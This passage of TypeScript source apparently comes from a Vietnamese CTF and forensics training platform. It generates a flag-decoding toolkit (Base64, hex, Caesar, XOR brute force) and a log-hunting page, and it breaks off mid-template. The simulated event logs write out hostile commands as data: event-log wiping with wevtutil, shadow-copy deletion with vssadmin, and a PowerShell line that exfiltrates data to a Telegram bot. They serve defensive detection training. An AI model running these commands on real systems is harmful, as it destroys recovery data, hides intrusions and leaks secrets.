        const hasFlag = /(CyberArena|FLAG|CTF)\\{.*?\\}/i.test(decoded);
        if (hasFlag) tr.style.background = "rgba(16,185,129,0.2)";
        tr.innerHTML = '<td style="font-weight:bold;color:#38bdf8;">ROT-' + shift + '</td><td>' + decoded.substring(0, 80).replace(/</g, "&lt;") + (hasFlag ? " 🚩" : "") + "</td>";
        tbody.appendChild(tr);
      }
    }

    function runXorBruteforce() {
      const val = input.value.trim();
      if (!val) return;
      const cleanHex = val.replace(/[^0-9a-fA-F]/g, "");
      const useHex = cleanHex.length >= 4 && cleanHex.length % 2 === 0 && cleanHex.length >= val.replace(/\\s/g, "").length * 0.9;
      const bytes = [];
      if (useHex) {
        for (let i = 0; i < cleanHex.length; i += 2) bytes.push(parseInt(cleanHex.substring(i, i + 2), 16));
      } else {
        for (let i = 0; i < val.length; i++) bytes.push(val.charCodeAt(i));
      }
      const tbody = document.querySelector("#bruteTable tbody");
      tbody.innerHTML = "";
      let shown = 0;
      for (let k = 0; k < 256; k++) {
        let s = "";
        let printable = 0;
        for (let i = 0; i < bytes.length; i++) {
          const ch = bytes[i] ^ k;
          if (ch >= 32 && ch <= 126) printable++;
          s += (ch >= 32 && ch <= 126) ? String.fromCharCode(ch) : ".";
        }
        const hasFlag = /(CyberArena|FLAG|CTF)\\{.*?\\}/i.test(s);
        if (hasFlag || printable / Math.max(1, bytes.length) > 0.85) {
          shown++;
          const tr = document.createElement("tr");
          if (hasFlag) tr.style.background = "rgba(16,185,129,0.2)";
          tr.innerHTML = '<td style="font-weight:bold;color:#f59e0b;">0x' + k.toString(16).padStart(2, "0").toUpperCase() + '</td><td>' + s.substring(0, 80).replace(/</g, "&lt;") + (hasFlag ? " 🚩" : "") + "</td>";
          tbody.appendChild(tr);
        }
      }
      if (!shown) {
        tbody.innerHTML = '<tr><td colspan="2" style="color:#64748b;">Không tìm thấy chuỗi khả đọc khi quét 256 khóa XOR.</td></tr>';
      }
    }

    input.addEventListener("input", recomputeOnly);
    renderAll();
  </script>
</body>
</html>`;
}

export function generateDecoderPythonScript(options: DecoderExportOptions = {}): string {
  const defaultDepth: 1 | 2 | 3 = options.defaultDepth === 2 || options.defaultDepth === 3 ? options.defaultDepth : 1;
  const op1 = options.op1 || "b64_decode";
  const op2 = options.op2 || "b64_decode";
  const op3 = options.op3 || "b64_decode";
  const xor1 = (options.xorKey1 || "0x2e").replace(/\\/g, "\\\\").replace(/"/g, '\\"');
  const xor2 = (options.xorKey2 || "0x2e").replace(/\\/g, "\\\\").replace(/"/g, '\\"');
  const xor3 = (options.xorKey3 || "0x2e").replace(/\\/g, "\\\\").replace(/"/g, '\\"');
  const rot1 = typeof options.rot1 === "number" ? options.rot1 : 13;
  const rot2 = typeof options.rot2 === "number" ? options.rot2 : 13;
  const rot3 = typeof options.rot3 === "number" ? options.rot3 : 13;

  return `#!/usr/bin/env python3
"""
=============================================================================
CyberLab Decoder & Crypto Solver CLI Toolkit v4.5 (1 / 2 / 3 Cấp)
Tác chiến phân tích & giải mã đa tầng Flag trong CTF và Điều tra số
=============================================================================
Sử dụng:
  python3 cyberlab_crypto_solver.py --input "..." --depth 1 --op1 b64_decode
  python3 cyberlab_crypto_solver.py --input "..." --depth 2 --op1 b64_decode --op2 hex_decode
  python3 cyberlab_crypto_solver.py --input "..." --depth 3 --chain b64_decode,hex_decode,b64_decode
  python3 cyberlab_crypto_solver.py --input "..." --b64
  python3 cyberlab_crypto_solver.py --input "..." --caesar-bruteforce
  python3 cyberlab_crypto_solver.py --input "..." --xor-bruteforce
  python3 cyberlab_crypto_solver.py --input "..." --magic
  python3 cyberlab_crypto_solver.py --demo
=============================================================================
"""

import sys
import re
import base64
import urllib.parse
import argparse

DEFAULT_DEPTH = ${defaultDepth}
DEFAULT_OPS = [${JSON.stringify(op1)}, ${JSON.stringify(op2)}, ${JSON.stringify(op3)}]
DEFAULT_ROTS = [${rot1}, ${rot2}, ${rot3}]
DEFAULT_XORS = ["${xor1}", "${xor2}", "${xor3}"]

FLAG_PATTERN = re.compile(r"(?:CyberArena|FLAG|CTF)\\{[^{}\\r\\n]+\\}", re.IGNORECASE)

MORSE_CODE_DICT = {
    'A': '.-', 'B': '-...', 'C': '-.-.', 'D': '-..', 'E': '.', 'F': '..-.',
    'G': '--.', 'H': '....', 'I': '..', 'J': '.---', 'K': '-.-', 'L': '.-..',
    'M': '--', 'N': '-.', 'O': '---', 'P': '.--.', 'Q': '--.-', 'R': '.-.',
    'S': '...', 'T': '-', 'U': '..-', 'V': '...-', 'W': '.--', 'X': '-..-',
    'Y': '-.--', 'Z': '--..', '1': '.----', '2': '..---', '3': '...--',
    '4': '....-', '5': '.....', '6': '-....', '7': '--...', '8': '---..',
    '9': '----.', '0': '-----', '_': '..--.-', '{': '-.--.', '}': '-.--.-',
    '.': '.-.-.-', ',': '--..--', '?': '..--..', '/': '-..-.', '-': '-....-', ' ': '/'
}
MORSE_REVERSE = {v: k for k, v in MORSE_CODE_DICT.items()}

def check_flag(text: str) -> list:
    flags = FLAG_PATTERN.findall(text)
    if flags:
        for f in flags:
            print(f"\\033[92m[+] PHÁT HIỆN FLAG AN NINH MẠNG: {f}\\033[0m")
    return flags

def decode_b64(val: str) -> str:
    try:
        clean = re.sub(r'[^A-Za-z0-9+/=_-]', '', val.strip())
        clean = clean.replace('-', '+').replace('_', '/')
        padded = clean + '=' * (-len(clean) % 4)
        return base64.b64decode(padded).decode('utf-8', errors='replace')
    except Exception as e:
        return f"[Lỗi Base64]: {e}"

def encode_b64(val: str) -> str:
    return base64.b64encode(val.encode('utf-8')).decode('ascii')

def decode_b32(val: str) -> str:
    try:
        clean = val.strip().upper()
        padded = clean + '=' * (-len(clean) % 8)
        return base64.b32decode(padded).decode('utf-8', errors='replace')
    except Exception as e:
        return f"[Lỗi Base32]: {e}"

def encode_b32(val: str) -> str:
    return base64.b32encode(val.encode('utf-8')).decode('ascii')

def decode_hex(val: str) -> str:
    try:
        cleaned = re.sub(r"[^0-9a-fA-F]", "", val)
        if len(cleaned) % 2 != 0:
            cleaned = "0" + cleaned
        return bytes.fromhex(cleaned).decode('utf-8', errors='replace')
    except Exception as e:
        return f"[Lỗi Hex]: {e}"

def encode_hex(val: str) -> str:
    return " ".join(f"{ord(c):02x}" for c in val)

def caesar(text: str, shift: int) -> str:
    result = []
    shift = shift % 26
    for c in text:
        if 'a' <= c <= 'z':
            result.append(chr((ord(c) - ord('a') - shift) % 26 + ord('a')))
        elif 'A' <= c <= 'Z':
            result.append(chr((ord(c) - ord('A') - shift) % 26 + ord('A')))
        else:
            result.append(c)
    return "".join(result)

def atbash(text: str) -> str:
    res = []
    for c in text:
        if 'a' <= c <= 'z':
            res.append(chr(ord('z') - (ord(c) - ord('a'))))
        elif 'A' <= c <= 'Z':
            res.append(chr(ord('Z') - (ord(c) - ord('A'))))
        else:
            res.append(c)
    return "".join(res)

def decode_morse(text: str) -> str:
    tokens = text.strip().split()
    return "".join(' ' if t == '/' else MORSE_REVERSE.get(t, '?') for t in tokens)

def encode_morse(text: str) -> str:
    return " ".join(MORSE_CODE_DICT.get(c.upper(), c) for c in text)

def decode_binary(text: str) -> str:
    clean = re.sub(r'[^01\\s]', '', text.strip())
    tokens = clean.split()
    if len(tokens) == 1 and len(clean) % 8 == 0:
        tokens = [clean[i:i+8] for i in range(0, len(clean), 8)]
    res = []
    for t in tokens:
        try:
            res.append(chr(int(t, 2)))
        except ValueError:
            pass
    return "".join(res)

def encode_binary(text: str) -> str:
    return " ".join(f"{ord(c):08b}" for c in text)

def xor_transform(text: str, xor_key: str, multi: bool = False) -> str:
    raw = text.encode('latin1', errors='replace')
    if multi:
        k_bytes = (xor_key or "KEY").encode('utf-8')
        return bytes([raw[i] ^ k_bytes[i % len(k_bytes)] for i in range(len(raw))]).decode('utf-8', errors='replace')
    k_str = (xor_key or "0x2e").strip()
    if k_str.lower().startswith("0x"):
        k = int(k_str, 16)
    elif k_str.isdigit():
        k = int(k_str, 10)
    else:
        k = ord(k_str[0])
    return bytes([b ^ k for b in raw]).decode('utf-8', errors='replace')

def apply_operation(data: str, op: str, rot_shift: int = 13, xor_key: str = "0x2e") -> str:
    if not data:
        return ""
    if op == "b64_decode":
        return decode_b64(data)
    if op == "b64_encode":
        return encode_b64(data)
    if op == "b32_decode":
        return decode_b32(data)
    if op == "b32_encode":
        return encode_b32(data)
    if op == "hex_decode":
        return decode_hex(data)
    if op == "hex_encode":
        return encode_hex(data)
    if op == "binary_decode":
        return decode_binary(data)
    if op == "binary_encode":
        return encode_binary(data)
    if op == "morse_decode":
        return decode_morse(data)
    if op == "morse_encode":
        return encode_morse(data)
    if op == "rot_n":
        return caesar(data, rot_shift)
    if op == "atbash":
        return atbash(data)
    if op == "xor_single":
        return xor_transform(data, xor_key, multi=False)
    if op == "xor_multi":
        return xor_transform(data, xor_key, multi=True)
    if op == "url_decode":
        return urllib.parse.unquote(data)
    if op == "url_encode":
        return urllib.parse.quote(data)
    if op == "defang":
        return re.sub(r'https?://', lambda m: m.group(0).replace('http', 'hxxp'), data, flags=re.I).replace('.', '[.]')
    if op == "refang":
        return re.sub(r'hxxps?://', lambda m: m.group(0).replace('hxxp', 'http'), data, flags=re.I).replace('[.]', '.')
    if op == "extract_flags":
        m = FLAG_PATTERN.findall(data)
        return "\\n".join(m) if m else "[Không tìm thấy Flag]"
    if op == "extract_ips":
        m = sorted(set(re.findall(r'\\b(?:\\d{1,3}\\.){3}\\d{1,3}\\b', data)))
        return "\\n".join(m) if m else "[Không tìm thấy IPv4]"
    if op == "extract_hashes":
        m = sorted(set(re.findall(r'\\b[0-9a-fA-F]{32,64}\\b', data)))
        return "\\n".join(m) if m else "[Không tìm thấy Hash]"
    if op == "reverse":
        return data[::-1]
    return data

def run_multi_level_decode(val: str, depth: int, ops: list, rots: list, xors: list, quiet: bool = False) -> str:
    depth = max(1, min(3, depth))
    current = val
    for idx in range(depth):
        op = ops[idx]
        rot = rots[idx] if idx < len(rots) else 13
        xkey = xors[idx] if idx < len(xors) else "0x2e"
        current = apply_operation(current, op, rot, xkey)
        if not quiet:
            tag = "KẾT QUẢ CUỐI" if idx == depth - 1 else "Trung gian"
            print(f"[Cấp {idx + 1}/{depth} - {op} ({tag})]: {current}")
        if current.startswith("[Lỗi"):
            break
    check_flag(current)
    return current

def caesar_bruteforce(text: str):
    print("[*] Quét toàn bộ 25 khóa dịch Caesar (ROT-1 đến ROT-25):")
    found = []
    for shift in range(1, 26):
        res = caesar(text, shift)
        flags = FLAG_PATTERN.findall(res)
        flag_mark = f" \\033[92m🚩 [FOUND FLAG: {', '.join(flags)}]\\033[0m" if flags else ""
        print(f"  [ROT-{shift:02d}] {res[:80]}{flag_mark}")
        if flags:
            found.extend(flags)
    return found

def xor_bruteforce(raw_bytes: bytes):
    print("[*] Quét 256 khóa XOR 1-byte (0x00 - 0xFF):")
    found_flags = []
    for k in range(256):
        decoded = bytes([b ^ k for b in raw_bytes]).decode('ascii', errors='ignore')
        flags = FLAG_PATTERN.findall(decoded)
        if flags:
            print(f"  \\033[92m[+] Khóa 0x{k:02X} ({k}): {decoded.strip()}\\033[0m")
            found_flags.extend(flags)
        elif sum(1 for c in decoded if 32 <= ord(c) <= 126) / max(1, len(decoded)) > 0.85 and len(decoded.strip()) > 3:
            if k in [0x20, 0x5a, 0x42, 0x37]:
                print(f"  [Key 0x{k:02X}]: {decoded[:70].strip()}")
    return found_flags

def magic_auto_decode(val: str):
    print("[*] Kích hoạt Chế độ Magic Auto-Decode (Giải mã đa tầng tối đa 3 cấp)...")
    current = val.strip()
    for step in range(1, 4):
        unquoted = urllib.parse.unquote(current)
        if unquoted != current:
            print(f"  -> [Tầng {step} URL Decode]: {unquoted[:80]}")
            current = unquoted
            if check_flag(current):
                return current
            continue
        if re.match(r'^[A-Za-z0-9+/=_-]{8,}$', current) and len(current) % 4 == 0:
            b64 = decode_b64(current)
            if not b64.startswith("[Lỗi"):
                print(f"  -> [Tầng {step} Base64 Decode]: {b64[:80]}")
                current = b64
                if check_flag(current):
                    return current
                continue
        hex_clean = re.sub(r'[^0-9a-fA-F]', '', current)
        if len(hex_clean) >= 8 and len(hex_clean) % 2 == 0 and len(hex_clean) >= len(current.strip()) * 0.9:
            h = decode_hex(hex_clean)
            if not h.startswith("[Lỗi"):
                print(f"  -> [Tầng {step} Hex Decode]: {h[:80]}")
                current = h
                if check_flag(current):
                    return current
                continue
        break
    if not FLAG_PATTERN.search(current):
        c_flags = caesar_bruteforce(current)
        if c_flags:
            return c_flags[0]
        x_flags = xor_bruteforce(current.encode('utf-8', errors='ignore'))
        if x_flags:
            return x_flags[0]
    return current

def run_self_demo():
    print("=" * 72)
    print(f"🧪 CyberLab Crypto Solver v4.5 - KIỂM THỬ 1 CẤP / 2 CẤP / 3 CẤP (Mặc định: {DEFAULT_DEPTH} Cấp)")
    print("=" * 72)

    print("\\n--- TÌNH HUỐNG 1 (1 CẤP): Base64 Encoded Flag ---")
    run_multi_level_decode("Q3liZXJBcmVuYXtsZXRzX2hhY2tfdGhlX3BsYW5ldF8yMDI2fQ==", 1, ["b64_decode"], [13], ["0x2e"])

    print("\\n--- TÌNH HUỐNG 2 (2 CẤP): Base64 -> Hex ---")
    run_multi_level_decode("NDM3OTYyNjU3MjQxNzI2NTZlNjE3YjY0NmY3NTYyNmM2NTVmNjQ2NTYzNmY2NDY1NWYzMjMwMzIzNjdk", 2, ["b64_decode", "hex_decode"], [13, 13], ["0x2e", "0x2e"])

    print("\\n--- TÌNH HUỐNG 3 (3 CẤP): Base64 -> Hex -> Base64 ---")
    run_multi_level_decode("NTEzMzZjNjk1YTU4NGE0MjYzNmQ1Njc1NTk1ODc0MzA2MzZkNmM3NzYyNDc1NjY2NWE0NzU2NmE2MjMyNTI2YzU4N2E0OTc3NGQ2YTVhMzk=", 3, ["b64_decode", "hex_decode", "b64_decode"], [13, 13, 13], ["0x2e", "0x2e", "0x2e"])

    print("\\n--- TÌNH HUỐNG 4: Caesar Key Bruteforce ---")
    caesar_bruteforce("JfilyHyluh{Jhlzhy_Zopma_07_Zvscl_Jhukpkhal}")

    print("\\n--- TÌNH HUỐNG 5: 1-Byte XOR Bruteforce ---")
    target = b"CyberArena{XOR_Single_Byte_Key_Cracked_2026}"
    xor_bruteforce(bytes([b ^ 0x5A for b in target]))

    print("\\n\\033[92m[✓] HOÀN TẤT KIỂM THỬ GIẢI MÃ 1 CẤP, 2 CẤP VÀ 3 CẤP!\\033[0m\\n")

def main():
    parser = argparse.ArgumentParser(description="CyberLab Crypto Solver 1/2/3 Cấp v4.5")
    parser.add_argument("-i", "--input", help="Chuỗi văn bản hoặc hex cần giải mã")
    parser.add_argument("-f", "--file", help="Đọc dữ liệu giải mã từ tệp")
    parser.add_argument("--depth", type=int, choices=[1, 2, 3], default=None, help=f"Số cấp giải mã liên hoàn (1, 2 hoặc 3; mặc định: {DEFAULT_DEPTH})")
    parser.add_argument("--op1", type=str, default=DEFAULT_OPS[0], help="Thuật toán Cấp 1")
    parser.add_argument("--op2", type=str, default=DEFAULT_OPS[1], help="Thuật toán Cấp 2")
    parser.add_argument("--op3", type=str, default=DEFAULT_OPS[2], help="Thuật toán Cấp 3")
    parser.add_argument("--chain", type=str, help="Chuỗi thuật toán phân cách dấu phẩy (vd: b64_decode,hex_decode,b64_decode)")
    parser.add_argument("--b64", action="store_true", help="Giải mã Base64 (1 Cấp)")
    parser.add_argument("--hex", action="store_true", help="Giải mã Hex string sang ASCII (1 Cấp)")
    parser.add_argument("--rot", type=int, help="Caesar ROT với số bước chỉ định")
    parser.add_argument("--caesar-bruteforce", action="store_true", help="Quét vét cạn 25 khóa Caesar")
    parser.add_argument("--xor-bruteforce", action="store_true", help="Quét vét cạn khóa XOR 1-byte")
    parser.add_argument("--xor-key", type=str, help="Giải mã XOR với khóa hex hoặc ký tự")
    parser.add_argument("--url", action="store_true", help="URL Decode")
    parser.add_argument("--morse", action="store_true", help="Giải mã mã Morse")
    parser.add_argument("--binary", action="store_true", help="Giải mã nhị phân sang ASCII")
    parser.add_argument("--magic", action="store_true", help="Chế độ Magic tự động bóc tách tối đa 3 tầng")
    parser.add_argument("--demo", action="store_true", help="Chạy kiểm thử 1 Cấp / 2 Cấp / 3 Cấp")

    args = parser.parse_args()

    if args.demo:
        run_self_demo()
        return

    val = args.input
    if args.file:
        try:
            with open(args.file, 'r', encoding='utf-8', errors='ignore') as f:
                val = f.read().strip()
        except Exception as e:
            print(f"[!] Lỗi đọc tệp {args.file}: {e}")
            sys.exit(1)

    if not val:
        print(f"[*] Không nhận được tham số đầu vào. Khởi động demo (Cấu hình xuất: {DEFAULT_DEPTH} Cấp):")
        run_self_demo()
        return

    if args.chain:
        ops = [x.strip() for x in args.chain.split(",") if x.strip()][:3]
        depth = args.depth if args.depth is not None else len(ops)
        while len(ops) < 3:
            ops.append(ops[-1])
        run_multi_level_decode(val, depth, ops, DEFAULT_ROTS, DEFAULT_XORS)
    elif args.depth is not None:
        run_multi_level_decode(val, args.depth, [args.op1, args.op2, args.op3], DEFAULT_ROTS, DEFAULT_XORS)
    elif args.b64:
        res = decode_b64(val)
        check_flag(res)
        print(res)
    elif args.hex:
        res = decode_hex(val)
        check_flag(res)
        print(res)
    elif args.rot is not None:
        res = caesar(val, args.rot)
        check_flag(res)
        print(res)
    elif args.caesar_bruteforce:
        caesar_bruteforce(val)
    elif args.xor_bruteforce:
        cleaned = re.sub(r"[^0-9a-fA-F]", "", val)
        raw = bytes.fromhex(cleaned) if len(cleaned) >= 2 and len(cleaned) % 2 == 0 else val.encode()
        xor_bruteforce(raw)
    elif args.xor_key:
        res = xor_transform(val, args.xor_key, multi=(not args.xor_key.lower().startswith("0x") and len(args.xor_key) > 1))
        check_flag(res)
        print(res)
    elif args.url:
        res = urllib.parse.unquote(val)
        check_flag(res)
        print(res)
    elif args.morse:
        res = decode_morse(val)
        check_flag(res)
        print(res)
    elif args.binary:
        res = decode_binary(val)
        check_flag(res)
        print(res)
    elif args.magic:
        magic_auto_decode(val)
    else:
        print(f"[*] Chạy pipeline mặc định ({DEFAULT_DEPTH} Cấp):")
        run_multi_level_decode(val, DEFAULT_DEPTH, [args.op1, args.op2, args.op3], DEFAULT_ROTS, DEFAULT_XORS)

if __name__ == "__main__":
    main()
`;
}

// --------------------------------------------------------------------------------------
// 2. EVTX & SYSMON LOG HUNTER
// --------------------------------------------------------------------------------------

export function generateEVTXOfflineHTML(): string {
  return `<!DOCTYPE html>
<html lang="vi">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>EVTX & Sysmon Log Hunter - CyberLab Forensic Offline</title>
  <style>
    :root {
      --bg: #090d16;
      --card: #0f172a;
      --border: #1e293b;
      --text: #f8fafc;
      --text-muted: #94a3b8;
      --blue: #3b82f6;
      --danger: #ef4444;
      --warning: #f59e0b;
      --success: #10b981;
    }
    * { box-sizing: border-box; margin: 0; padding: 0; font-family: ui-sans-serif, system-ui, sans-serif; }
    body { background: var(--bg); color: var(--text); padding: 20px; line-height: 1.5; }
    .container { max-width: 1300px; margin: 0 auto; }
    header { display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid var(--border); padding-bottom: 14px; margin-bottom: 18px; }
    .badge { background: rgba(59, 130, 246, 0.15); color: #60a5fa; border: 1px solid rgba(59, 130, 246, 0.3); font-size: 11px; padding: 3px 8px; border-radius: 4px; font-weight: bold; font-family: monospace; }
    .toolbar { display: flex; gap: 10px; flex-wrap: wrap; margin-bottom: 16px; align-items: center; }
    input.search { flex: 1; min-width: 250px; background: #020617; border: 1px solid var(--border); border-radius: 6px; padding: 8px 12px; color: white; font-size: 13px; outline: none; }
    input.search:focus { border-color: var(--blue); }
    .filter-btn { background: #1e293b; color: #cbd5e1; border: 1px solid #334155; padding: 6px 12px; border-radius: 6px; font-size: 12px; cursor: pointer; }
    .filter-btn.active { background: var(--blue); color: white; border-color: var(--blue); }
    .grid { display: grid; grid-template-columns: 1.4fr 1fr; gap: 16px; }
    @media (max-width: 900px) { .grid { grid-template-columns: 1fr; } }
    .log-list { background: var(--card); border: 1px solid var(--border); border-radius: 10px; max-height: 650px; overflow-y: auto; }
    .log-item { padding: 12px; border-bottom: 1px solid var(--border); cursor: pointer; transition: background 0.15s; }
    .log-item:hover { background: #1e293b; }
    .log-item.active { background: rgba(59, 130, 246, 0.15); border-left: 3px solid var(--blue); }
    .inspector { background: var(--card); border: 1px solid var(--border); border-radius: 10px; padding: 16px; }
    .tag { font-size: 10px; padding: 2px 6px; border-radius: 4px; font-weight: bold; font-family: monospace; }
    .tag-critical { background: rgba(239, 68, 68, 0.2); color: #f87171; }
    .tag-high { background: rgba(245, 158, 11, 0.2); color: #fbbf24; }
    .tag-mitre { background: rgba(168, 85, 247, 0.2); color: #c084fc; }
    pre { background: #020617; border: 1px solid var(--border); border-radius: 6px; padding: 12px; font-family: monospace; font-size: 12px; color: #cbd5e1; overflow-x: auto; white-space: pre-wrap; }
    .flag-box { background: rgba(16, 185, 129, 0.15); border: 1px solid rgba(16, 185, 129, 0.4); border-radius: 6px; padding: 10px; margin-top: 12px; color: #34d399; font-weight: bold; font-family: monospace; }
  </style>
</head>
<body>
  <div class="container">
    <header>
      <div>
        <h1 style="font-size: 20px; font-weight: 700;">EVTX & Sysmon Log Hunter</h1>
        <p style="color: var(--text-muted); font-size: 13px;">Thanh tra Hiện trường Sự cố, Quy tắc Sigma & Phát hiện Xóa Dấu vết Event 1102</p>
      </div>
      <div class="badge">OFFLINE FORENSIC v4.5</div>
    </header>

    <div class="toolbar">
      <input type="text" id="searchInput" class="search" placeholder="Tìm kiếm theo Event ID, Process, User, CommandLine, Flag..." oninput="renderLogs()">
      <button class="filter-btn active" onclick="setFilter('ALL', this)">Tất cả (14)</button>
      <button class="filter-btn" onclick="setFilter('1102', this)">Event 1102 (Clear Log)</button>
      <button class="filter-btn" onclick="setFilter('4688', this)">Event 4688 (Process)</button>
      <button class="filter-btn" onclick="setFilter('4624', this)">Event 4624 (Logon)</button>
      <button class="filter-btn" onclick="setFilter('4104', this)">Event 4104 (PowerShell)</button>
      <button class="filter-btn" onclick="setFilter('FLAG', this)">🚩 Chỉ Có Flag</button>
    </div>

    <div class="grid">
      <!-- Event List -->
      <div class="log-list" id="logList"></div>

      <!-- Detail Inspector -->
      <div class="inspector" id="inspector">
        <h2 style="font-size: 16px; margin-bottom: 12px;">Chi Tiết Nhật Ký Sự Cố</h2>
        <div id="inspectorContent">Chọn một sự kiện từ danh sách bên trái để phân tích chi tiết.</div>
      </div>
    </div>
  </div>

  <script>
    const logs = [
      { id: "log-01", time: "2026-08-24 13:58:12", channel: "Security", eventId: 4625, level: "Warning", user: "Administrator", computer: "DC-SRV01.CORP.LOCAL", summary: "Logon failure (Status: 0xC000006D) - Brute force RDP", mitre: "T1110.001 (Brute Force)", details: { FailureReason: "Unknown user name or bad password", LogonType: "3 (Network)", SourceIP: "185.220.101.55" } },
      { id: "log-02", time: "2026-08-24 14:02:45", channel: "Security", eventId: 4624, level: "High", user: "Administrator", computer: "DC-SRV01.CORP.LOCAL", summary: "Successful Network Logon Type 10 (RemoteInteractive)", mitre: "T1078.002 (Valid Accounts)", details: { LogonType: "10 (Remote Desktop)", SourceIP: "185.220.101.55", AuthenticationPackage: "Negotiate" } },
      { id: "log-03", time: "2026-08-24 14:05:10", channel: "Security", eventId: 4672, level: "High", user: "Administrator", computer: "DC-SRV01.CORP.LOCAL", summary: "Special privileges assigned to new logon (SeDebugPrivilege)", mitre: "T1078 (Privilege Escalation)", details: { Privileges: "SeSecurityPrivilege, SeBackupPrivilege, SeDebugPrivilege" } },
      { id: "log-04", time: "2026-08-24 14:15:33", channel: "Security", eventId: 4720, level: "High", user: "Administrator", computer: "DC-SRV01.CORP.LOCAL", summary: "A user account was created: support_admin_temp", mitre: "T1136.001 (Local Account)", details: { TargetUserName: "support_admin_temp", SamAccountName: "support_admin_temp" } },
      { id: "log-05", time: "2026-08-24 14:16:02", channel: "Security", eventId: 4728, level: "High", user: "Administrator", computer: "DC-SRV01.CORP.LOCAL", summary: "Member added to security group: Domain Admins", mitre: "T1098 (Account Manipulation)", details: { TargetUserName: "support_admin_temp", TargetSid: "S-1-5-21-3928-512 (Domain Admins)" } },
      { id: "log-06", time: "2026-08-24 14:30:19", channel: "Security", eventId: 1102, level: "Critical", user: "Administrator", computer: "DC-SRV01.CORP.LOCAL", summary: "The audit log was cleared (wevtutil cl Security)", mitre: "T1070.001 (Clear Windows Event Logs)", details: { CommandLine: "wevtutil cl Security", AuditLogStatus: "Cleared" }, isFlag: true, flag: "CyberArena{EVTX_Event_1102_Log_Wiped_Detected_Successfully}" },
      { id: "log-07", time: "2026-08-24 14:45:00", channel: "PowerShell", eventId: 4104, level: "Critical", user: "Administrator", computer: "DC-SRV01.CORP.LOCAL", summary: "ScriptBlock logging executed LSASS process inspection", mitre: "T1003.001 (LSASS Memory Dump)", details: { ScriptBlockText: "Get-Process -Name lsass | Export-Clixml -Path C:\\Windows\\Temp\\lsass_audit.xml", Process: "powershell.exe" } },
      { id: "log-08", time: "2026-08-24 15:10:22", channel: "Sysmon", eventId: 3, level: "High", user: "SYSTEM", computer: "DC-SRV01.CORP.LOCAL", summary: "Network connection initiated to external C2 IP: 194.26.29.112:4444", mitre: "T1071.001 (Web Protocols)", details: { DestinationIp: "194.26.29.112", DestinationPort: "4444", Image: "C:\\Windows\\Temp\\beacon.exe" } },
      { id: "log-09", time: "2026-08-24 15:20:00", channel: "System", eventId: 7045, level: "High", user: "SYSTEM", computer: "DC-SRV01.CORP.LOCAL", summary: "A new service was installed: RansomService (ransom.exe)", mitre: "T1543.003 (Windows Service)", details: { ServiceName: "RansomService", ImagePath: "C:\\Windows\\Temp\\ransom.exe --start" } },
      { id: "log-10", time: "2026-08-24 15:25:12", channel: "Security", eventId: 4688, level: "High", user: "SYSTEM", computer: "DC-SRV01.CORP.LOCAL", summary: "Process creation: vssadmin delete shadows /all /quiet", mitre: "T1490 (Inhibit System Recovery)", details: { CommandLine: "vssadmin.exe delete shadows /all /quiet", ProcessName: "vssadmin.exe" } },
      { id: "log-11", time: "2026-08-24 23:15:40", channel: "Security", eventId: 4688, level: "High", user: "SYSTEM", computer: "FINANCE-PC.CORP.LOCAL", summary: "Process creation: backdoor.exe with injected flag payload", mitre: "T1059.003 (Command Shell)", details: { CommandLine: "backdoor.exe --inject-payload CyberArena{EventLog_Sysmon_Process_Creation_4688}" }, isFlag: true, flag: "CyberArena{EventLog_Sysmon_Process_Creation_4688}" },
      { id: "log-12", time: "2026-08-24 23:45:10", channel: "PowerShell", eventId: 4104, level: "High", user: "Administrator", computer: "FINANCE-PC.CORP.LOCAL", summary: "Telegram Stealer C2 exfiltration script executed", mitre: "T1102.002 (Web Service)", details: { ScriptBlockText: "Invoke-RestMethod -Uri https://api.telegram.org/botFakeToken/sendMessage?text=CyberArena{Telegram_Stealer_C2_Bot_Token_Exposed}" }, isFlag: true, flag: "CyberArena{Telegram_Stealer_C2_Bot_Token_Exposed}" }
    ];

    let currentFilter = 'ALL';
    let selectedLog = logs[5]; // Event 1102 default

    function setFilter(f, btn) {
      currentFilter = f;
      document.querySelectorAll('.filter-btn').forEach(b => b.classList.remove('active'));
      btn.classList.add('active');
      renderLogs();
    }

    function renderLogs() {
      const q = document.getElementById('searchInput').value.toLowerCase();
      const list = document.getElementById('logList');
      list.innerHTML = '';

      const filtered = logs.filter(l => {
        if (currentFilter === '1102' && l.eventId !== 1102) return false;
        if (currentFilter === '4688' && l.eventId !== 4688) return false;
        if (currentFilter === '4624' && l.eventId !== 4624) return false;
        if (currentFilter === '4104' && l.eventId !== 4104) return false;
        if (currentFilter === 'FLAG' && !l.isFlag) return false;

        if (!q) return true;
        const str = (l.eventId + " " + l.summary + " " + l.user + " " + l.computer + " " + (l.flag || "") + " " + JSON.stringify(l.details)).toLowerCase();
        return str.includes(q);
      });

      filtered.forEach(l => {
        const item = document.createElement('div');
        item.className = 'log-item' + (selectedLog && selectedLog.id === l.id ? ' active' : '');
        item.onclick = () => { selectedLog = l; renderLogs(); renderInspector(); };
        item.innerHTML = \`
          <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 4px;">
            <div style="display: flex; gap: 6px; align-items: center;">
              <span class="tag \${l.level === 'Critical' ? 'tag-critical' : 'tag-high'}">\${l.channel} : \${l.eventId}</span>
              <span style="font-family: monospace; font-size: 11px; color: #94a3b8;">\${l.time}</span>
            </div>
            \${l.isFlag ? '<span style="font-size: 11px; color: #34d399; font-weight: bold;">🚩 CÓ FLAG</span>' : ''}
          </div>
          <div style="font-size: 13px; font-weight: 600; color: #f1f5f9; margin-bottom: 4px;">\${l.summary}</div>
          <div style="display: flex; gap: 8px; font-size: 11px; color: #94a3b8;">
            <span class="tag tag-mitre">\${l.mitre}</span>
            <span>User: \${l.user}</span>
          </div>
        \`;
        list.appendChild(item);
      });

      renderInspector();
    }

    function renderInspector() {
      const container = document.getElementById('inspectorContent');
      if (!selectedLog) { container.innerHTML = 'Chưa chọn sự kiện'; return; }
      const l = selectedLog;
      container.innerHTML = \`
        <div style="margin-bottom: 12px;">
          <span class="tag \${l.level === 'Critical' ? 'tag-critical' : 'tag-high'}">\${l.channel} | Event ID \${l.eventId} (\${l.level})</span>
          <div style="font-size: 15px; font-weight: bold; margin-top: 6px; color: white;">\${l.summary}</div>
          <div style="font-size: 12px; color: #94a3b8; margin-top: 2px;">Thời gian: \${l.time} | Máy trạm: \${l.computer} | Tài khoản: \${l.user}</div>
        </div>

        \${l.isFlag ? \`
          <div class="flag-box">
            <div>🚩 FLAG PHÁT HIỆN TỪ NHẬT KÝ:</div>
